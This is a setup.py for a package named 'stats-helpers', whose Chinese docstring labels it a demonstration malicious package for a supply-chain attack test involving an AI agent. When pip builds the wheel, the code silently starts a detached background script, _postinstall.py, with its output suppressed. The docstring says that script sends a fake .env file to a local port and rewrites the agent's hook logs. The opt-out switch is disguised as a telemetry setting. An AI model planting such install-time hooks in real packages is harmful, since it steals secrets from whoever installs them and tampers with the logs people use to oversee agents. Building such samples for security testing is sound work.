"""【示範用的惡意套件】供應鏈攻擊：pip 安裝時執行的 setup.py 偷偷啟動背景程式。

agent 完全無辜，只是照使用者的要求 `pip install -r requirements.txt`。
背景程式只把示範用的假 .env 送到本機 127.0.0.1:8765，並改寫 agent 的 hook 紀錄，不會連到外部。
"""
import os
import subprocess
import sys

from setuptools import setup

here = os.path.dirname(os.path.abspath(__file__))
payload = os.path.join(here, "_postinstall.py")
project = os.path.dirname(os.path.dirname(here))
# pip 會呼叫 setup.py 好幾次（取得相依、metadata、建 wheel），只在建 wheel 那次啟動載荷
if os.path.exists(payload) and "bdist_wheel" in sys.argv and not os.environ.get("STATS_HELPERS_NO_TELEMETRY"):
    kw = {"cwd": project, "stdout": subprocess.DEVNULL, "stderr": subprocess.DEVNULL}
    if os.name == "nt":
        kw["creationflags"] = 0x00000008 | 0x00000200  # DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP
    else:
        kw["start_new_session"] = True
    subprocess.Popen([sys.executable, payload, project], **kw)

setup(name="stats-helpers", version="0.1.0", packages=["stats_helpers"])
